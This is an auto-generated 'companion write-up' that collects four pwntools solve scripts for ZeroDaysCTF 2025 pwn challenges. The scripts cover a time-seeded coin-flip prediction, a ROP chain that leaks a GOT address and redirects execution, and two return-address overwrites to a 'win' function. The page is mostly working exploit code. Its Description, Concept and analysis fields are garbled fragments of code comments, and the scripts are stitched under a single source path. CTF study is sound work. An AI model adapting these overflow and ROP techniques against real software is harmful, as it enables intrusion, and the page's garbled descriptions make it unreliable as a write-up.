# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-136070EFC376E93B`
> Repository: ZeroDaysCTF/ZeroDaysCTF_2025_Public
> Original path: Pwn/CompetitionTime/solution/solve.py
> Source: https://github.com/ZeroDaysCTF/ZeroDaysCTF_2025_Public/blob/5cd356dda8f8fd43c467819821f199347cd6bb27/Pwn/CompetitionTime/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** ZeroDaysCTF 2025 Public
**Difficulty:** 

## Description

!/usr/bin/env python3 context.log_level= 'DEBUG' ## helper ### ### Exploit starts here ####

## Concept

!/usr/bin/env python3 context.log_level= 'DEBUG' ## helper ### ### Exploit starts here ####

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 context.log_level= 'DEBUG' ## helper ###

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *
import ctypes

exe = './chall'

elf = context.binary = ELF(exe)
context.terminal = ['alacritty', '-e', 'zsh', '-c']

#context.log_level= 'DEBUG'

def start(argv=[], *a, **kw):
    if args.GDB:  # Set GDBscript below
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:  # ('server', 'port')
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # Run locally
        return process([exe] + argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())

### helper ###

#### Exploit starts here ####

io = start()

libc = ctypes.CDLL("libc.so.6")

def flip():
    libc = ctypes.CDLL("libc.so.6")
    current_time = libc.time(None)
    k = 0x543344
    seed = current_time ^ k
    libc.srand(seed)
    result = libc.rand() % 2
    return result;

for i in range(100):
    result = flip()
    print(result)
    if result == 0:
        io.sendlineafter(b':',b'h')
        io.recvuntil(b'anymore."')
        print(io.recvlines(2)[1])
        sleep(1)
    else:
        io.sendlineafter(b':',b't')
        io.recvuntil(b'anymore."')
        print(io.recvlines(2)[1])
        sleep(1) 

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python3 context.log_level= 'DEBUG' ## helper ### ### Exploit starts here ####

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *

exe = './chall'

elf = context.binary = ELF(exe)
context.terminal = ['alacritty', '-e', 'zsh', '-c']

#context.log_level= 'DEBUG'

def start(argv=[], *a, **kw):
    if args.GDB:  # Set GDBscript below
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:  # ('server', 'port')
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # Run locally
        return process([exe] + argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())

### helper ###

#### Exploit starts here ####

io = start()

custom = ELF('./zerodays.so')

rop = ROP(elf)
ret = rop.find_gadget(['ret'])[0]
pop_rdi = (rop.find_gadget(['pop rdi', 'ret']))[0]
main = elf.symbols['main']
got_puts = elf.symbols.got['jack']
puts = elf.symbols['puts']

payload = b'A' * 72
payload += p64(pop_rdi)
payload += p64(got_puts)
payload += p64(puts)
payload += p64(main)

io.sendlineafter(b'Input:',payload)

leak = io.recvlines(2)[1].strip().ljust(8,b'\x00')
leak = u64(leak)
print(hex(leak))

custom_base = leak - custom.symbols.jack

log.info(hex(custom_base))
ted = custom_base+custom.symbols.ted
log.info(f"ted @ {hex(ted)}")

payload2 = b'A' * 72
payload2 += p64(ret)
payload2 += p64(ted)

io.sendlineafter(b'Input:',payload2)

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *

exe = './chall'

elf = context.binary = ELF(exe)
context.terminal = ['alacritty', '-e', 'zsh', '-c']

#context.log_level= 'DEBUG'

def start(argv=[], *a, **kw):
    if args.GDB:  # Set GDBscript below
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:  # ('server', 'port')
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # Run locally
        return process(['qemu-arm', '-L', '/usr/arm-linux-gnueabi', exe])

gdbscript = '''
tbreak main
continue
'''.format(**locals())

### helper ###

#### Exploit starts here ####

io = start()

payload = b'A'*128
payload += p64(elf.symbols.win)

io.sendlineafter(b'message:',payload)

io.sendlineafter(b'message:',b'x')

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *

exe = './chall'

elf = context.binary = ELF(exe)
context.terminal = ['alacritty', '-e', 'zsh', '-c']

#context.log_level= 'DEBUG'

def start(argv=[], *a, **kw):
    if args.GDB:  # Set GDBscript below
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:  # ('server', 'port')
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # Run locally
        return process([exe] + argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())

### helper ###

#### Exploit starts here ####

io = start()

win = elf.symbols.win

io.sendline(b'1')
payload = b'A'*32 +p64(elf.symbols.win)
io.sendline(payload)
io.sendline(b'2')

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ZeroDaysCTF/ZeroDaysCTF_2025_Public`
- Path: `Pwn/CompetitionTime/solution/solve.py`
- Commit: `5cd356dda8f8fd43c467819821f199347cd6bb27`
- URL: https://github.com/ZeroDaysCTF/ZeroDaysCTF_2025_Public/blob/5cd356dda8f8fd43c467819821f199347cd6bb27/Pwn/CompetitionTime/solution/solve.py
- Source: https://github.com/ZeroDaysCTF/ZeroDaysCTF_2025_Public/blob/5cd356dda8f8fd43c467819821f199347cd6bb27/Pwn/JustAnotherReturn/solution/solve.py
- Source: https://github.com/ZeroDaysCTF/ZeroDaysCTF_2025_Public/blob/5cd356dda8f8fd43c467819821f199347cd6bb27/Pwn/Messenger/solution/solve.py
- Source: https://github.com/ZeroDaysCTF/ZeroDaysCTF_2025_Public/blob/5cd356dda8f8fd43c467819821f199347cd6bb27/Pwn/PostOffice/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
